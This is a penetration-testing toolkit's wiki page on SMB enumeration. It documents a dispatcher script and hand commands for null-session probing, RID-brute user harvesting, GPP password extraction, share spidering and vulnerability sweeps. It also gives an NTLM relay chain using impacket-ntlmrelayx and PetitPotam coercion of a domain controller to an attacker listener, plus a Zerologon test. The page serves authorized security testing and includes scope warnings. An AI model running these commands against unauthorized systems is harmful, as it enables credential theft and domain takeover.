---
service: smb
title: SMB / CIFS
ports: 445, 139
aliases: cifs, samba, netbios-ssn
---

# SMB — quick wins

**When you see it:** 445/tcp open and `nxc smb H -u '' -p ''` returns `[+]` without
`ACCESS_DENIED` → null session active; or SMB signing reported as disabled/not-required →
the host is a candidate NTLM-relay *destination*. Relay still needs a captured or coerced
NTLM authentication (and a cooperating client); the dispatcher only labels the
destinations, it does not demonstrate that relay actually succeeds.

> Authorized testing only. The dispatcher **also runs the installed `smb-vuln-*` NSE
> suite** against every target (see Quick wins → EternalBlue / vuln sweep below). That
> family can include intrusive, exploit, or DoS checks on some nmap builds and is **not**
> gated behind `--write` — obtain approval for authenticated/vuln scanning before running
> `enum-smb.sh`. Steps marked ✏️ write to or coerce from the target; get sign-off before
> proceeding and document every action.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-smb.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-smb.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `445, 139`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_DC_IP`
  - `ENUM_DOMAIN`
  - `ENUM_PARALLEL`
  - `ENUM_PASS`
  - `ENUM_RID_BRUTE_MAX`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `enum4linux`
- `impacket`
- `nmap`
- `nxc`
- `samba`
- `smbmap`

### Phase catalog

- **1 / discovery** — Port probe, host/path reconnaissance
- **2 / enumeration** — SMB surface enumeration

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): LIVE-REAL-FINDING.
- v5 real-network sweep (v0.36.23): **LIVE-REAL-FINDING** against `127.0.0.1:445` (rc=0) — samba default public share; real SMB2 handshake

<!-- v36_25_ref_end -->

## Triage — read the dispatcher's evidence first

Before you re-run anything by hand, open the artifacts the dispatcher already
produced under `$ENUM_SMB_OUT/<host>/`:

- `nxc_smb_full.txt` — null + guest probe, share listing, `--pass-pol`,
  `--users --groups`, `--sessions`, and `--loggedon-users` all in one place.
- `rpc_anon.txt` — anonymous `rpcclient -U '' -N` run of `enumdomusers`,
  `enumdomgroups`, `querydominfo`, `srvinfo`, and `netshareenumall`. If this file
  contains rows, null-session RPC is live without needing the manual commands
  below.
- `_users.lst` — deduplicated usernames harvested from `nxc --users` and the
  RID-brute output; feeds every downstream credential attack.
- `_relay_candidates.txt` — hosts the dispatcher labelled as signing-disabled
  or signing-not-required (NTLM relay *destinations*).
- `_petitpotam_signal.txt` — PetitPotam probe output; look for `flags:` or
  `printers:` lines before you trust the companion `_petitpotam_hint.txt`
  playbook — the hint file is emitted whenever a DC IP + relay candidate exist,
  **not** gated on validated anonymous `lsarpc` reachability.
- `_shadow_creds_hint.txt` — emitted whenever `--user` and `--dc-ip` are set;
  separately validate ACL, LDAP-signing posture, and AD functional level 2016+
  before chasing it.

The hand commands below are the primitives those artifacts wrap — reach for them
only when the dispatcher output is missing, stale, or you need to re-probe from a
different source address.

```sh
nxc smb H -u '' -p ''                         # null session probe; [+] = open
nxc smb H -u 'guest' -p '' --shares           # guest session + share listing
nmap -Pn -p445 --script smb-security-mode,smb2-security-mode H
smbclient -N -L //H                            # list shares; null session
```

## Quick wins

### Null-session / guest share listing and spidering
```sh
nxc smb H -u '' -p '' --shares --pass-pol --users
smbclient -N //H/SHARE                         # browse specific share
nxc smb H -u '' -p '' --spider SHARE --pattern ''
```
*Why:* Confirms readable/writable shares without credentials. SYSVOL is always worth
listing even authenticated — look for scripts and GPP XML files.

### RID-brute username harvest
```sh
nxc smb H -u '' -p '' --rid-brute 10000
enum4linux-ng -A -oJ ./e4l H
```
*Why:* RID cycling over the null/guest session enumerates domain users without valid
creds. Feed the resulting `_users.lst` into Kerberos attacks.

### Password policy dump
```sh
nxc smb H -u '' -p '' --pass-pol
```
*Why:* Reveals lockout threshold and observation window before you spray anything.
**Always check this before any credential attacks.**

### GPP cpassword (SYSVOL Groups.xml) ✏️
```sh
nxc smb H -u U -p P -d DOMAIN -M gpp_password
```
*Why:* Searches SYSVOL for XML files containing the `cpassword` attribute — encrypted
with a Microsoft-published AES key, trivially reversible. Yields plaintext domain
credentials when Group Policy Preferences were used to set passwords. Requires at least
a domain user. `standalones/windows/Get-GPPCPassword.ps1` is the on-host variant.

### Authenticated share spider ✏️
```sh
nxc smb H -u U -p P -d DOMAIN --spider_plus
smbmap -H H -u U -p P -d DOMAIN -R --depth 3
```
*Why:* Recursively lists and fingerprints every readable share — finds config files,
credentials, DB connection strings, backups.

### NTLM relay (signing disabled) ✏️
```sh
# Terminal A — capture and relay (target must have signing disabled/not-required)
impacket-ntlmrelayx -t smb://RELAY_TARGET -smb2support -c 'whoami /all'

# Terminal B — coerce DC auth via PetitPotam
python3 PetitPotam.py -u U -p P -d DOMAIN ATT DC
# Or: coercer.py -u U -p P -d DOMAIN --target DC --listener ATT
```
*Why:* Hosts with SMB signing disabled or not-required will accept relayed NTLM
authentication. Coercing a DC forces it to authenticate to ATT; that credential is
relayed to a signing-disabled target for SYSTEM access, SAM dump, or LDAP abuse. The
dispatcher flags relay candidates in `_relay_candidates.txt`.

### SMB vulnerability sweep (every installed `smb-vuln-*` NSE) ✏️

The dispatcher fires `nmap --script smb-vuln-*,smb-protocols,smb-security-mode,smb2-security-mode`
against every target — that `smb-vuln-*` glob runs **every** NSE script on the probing host
whose filename starts with `smb-vuln-`, so coverage is installation-dependent (treat it as
"whatever Kali/Parrot/Debian shipped") and it is **not** an MS17-010-only check. Typical
scripts in that family and the CVEs they report:

| NSE script | CVE |
|---|---|
| `smb-vuln-ms06-025` | CVE-2006-2370 |
| `smb-vuln-ms07-029` | CVE-2007-1748 |
| `smb-vuln-ms08-067` | CVE-2008-4250 |
| `smb-vuln-ms09-050` | SMBv1 kernel RCE (CVE-2009-3103) |
| `smb-vuln-regsvc-dos` | CVE-2010-2550 |
| `smb-vuln-ms10-054` | CVE-2010-2729 (DoS) |
| `smb-vuln-ms17-010` | CVE-2017-0143 (EternalBlue) |
| `smb-vuln-cve-2017-7494` | CVE-2017-7494 (SambaCry) |
| `smb-vuln-webexec` | CVE-2018-15442 (Cisco WebEx DLL hijack over SMB) |

Dispatcher output lives in `$ENUM_SMB_OUT/<host>/nmap_smb_vuln.*`. The sweep includes
intrusive checks (regsvc DoS, SambaCry probe); do not run `enum-smb.sh` outside the
approved window.

### MS17-010 (EternalBlue) focused re-run ✏️
```sh
nmap -Pn -p445 --script smb-vuln-ms17-010 H
```
*Why:* MS17-010 affects unpatched Windows 7 / Server 2008 R2 and enables unauthenticated
RCE. If the dispatcher's sweep reported `VULNERABLE`, re-run the single script with full
output for the write-up. Actual exploitation requires Metasploit
`exploit/windows/smb/ms17_010_eternalblue` or impacket `eternalblue.py` (separate exploit
step).

### Zerologon check (CVE-2020-1472) — not in the dispatcher
```sh
python3 zerologon_tester.py DC$ DC   # from dirkjanm/CVE-2020-1472
```
*Why:* Unpatched DCs allow unauthenticated reset of the DC machine account password via
the Netlogon protocol — instant domain compromise. **The aranum dispatcher does not test
CVE-2020-1472** (Netlogon lives on MS-RPC, not the SMB endpoint sweep); run the tester by
hand when the target is a DC. **Check only, do not exploit without explicit scope
approval** (resetting breaks domain replication).

## aranum helpers

- `aranumtoolkit/network/enum-smb.sh` — produced this finding. Per host it runs
  `nxc smb` (null + guest, `--shares --pass-pol --users --groups --sessions
  --loggedon-users`), `enum4linux-ng -A`, an anonymous `rpcclient -U '' -N`
  batch (`enumdomusers`, `enumdomgroups`, `querydominfo`, `srvinfo`,
  `netshareenumall`), `smbmap`, and the `smb-vuln-*,smb-protocols,
  smb-security-mode,smb2-security-mode` nmap script set. It auto-flags signing
  destinations in `_relay_candidates.txt`.
- **About `_petitpotam_hint.txt`:** it is generated whenever **`--dc-ip` is set
  and `_relay_candidates.txt` is non-empty** — the dispatcher does **not**
  gate it on the anonymous `lsarpc` probe actually returning `flags:` or
  `printers:`. Before you follow the playbook inside the hint, check
  `_petitpotam_signal.txt` for a real coercion surface (EFSRPC / SPOOLSS /
  DFSNM responses) and confirm you captured auth during a test coercion.
- **About `_shadow_creds_hint.txt`:** it fires on just `--user` + `--dc-ip`;
  the actual Shadow Credentials attack additionally requires `GenericWrite` /
  `msDS-KeyCredentialLink` write on the target object, LDAP signing + channel
  binding **not** both required, and AD **functional level 2016+**. Validate
  those three before chasing the hint.
- `standalones/windows/Get-GPPCPassword.ps1` — on-host GPP cpassword extractor.
- `standalones/windows/Get-PetitPotamSignals.ps1` / `Test-CoercedAuth.ps1` — host-local
  coercion signal checks.
- `standalones/creds/spray-scheduler.py` — rate-limited credential spray (SMB/WinRM).
- `standalones/creds/hash-format.py` — normalize captured hashes to hashcat input.

> The `Capabilities (aranum v0.36.18)` block below is auto-synced from the
> dispatcher's declared CLI flags and its `aranum_capability_tools` manifest —
> that manifest currently lists tools the dispatcher *could* delegate to
> (including `enum4linux`, `host`, `smbclient`, and `impacket-ntlmrelayx`), not
> only the tools it actually executes. The authoritative list of what runs per
> host is the paragraph above this block.

## Gotchas
- `MESSAGE_SIGNING_REQUIRED` on the DC itself means relay to the DC won't work; relay
  to workstations instead (workstations rarely enforce signing).
- Null session enumeration is blocked by default on Windows Server 2019+; guest account
  disabled similarly — try `'a'` / `''` as user if `''`/`''` fails.
- `--spider_plus` can be very slow on large environments; scope with `--share SHARE`.
- EternalBlue NSE has false-positives on some patched hosts — correlate with OS version
  from `smb-os-discovery` or nxc output.
- Zerologon test from dirkjanm resets the machine account to an empty hash — **always
  restore immediately** via the companion restore script if you trigger it.

## Sources
- HackTricks `pentesting-smb`; NetExec wiki enumeration / null-sessions;
  0xdf SMB Enum Cheatsheet; PayloadsAllTheThings AD — NTLM Relay;
  PetitPotam — NTLM Relay to AD CS (pentestlab.blog); CVE-2020-1472 dirkjanm.

The SMB dispatcher chains `nxc`, `enum4linux-ng`, `rpcclient`, `smbclient`, `smbmap` and `impacket-*` — a missing tool is logged as a skipping-dependency note with which install name provides it.

<!-- rev10:capabilities:start -->
<!-- synced from enum-smb.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--no-rpc`
- `--output`
- `--port`
- `--targets`
- `--write`

### External tools used

`enum4linux`, `enum4linux-ng`, `host`, `impacket`, `impacket-ntlmrelayx`, `nmap`, `rpcclient`, `smbclient`, `smbmap`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-smb.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `dperson/samba`

**Wire-protocol surface:** dperson/samba serves Samba on 445/tcp with a world-rw test share.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `15.85s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

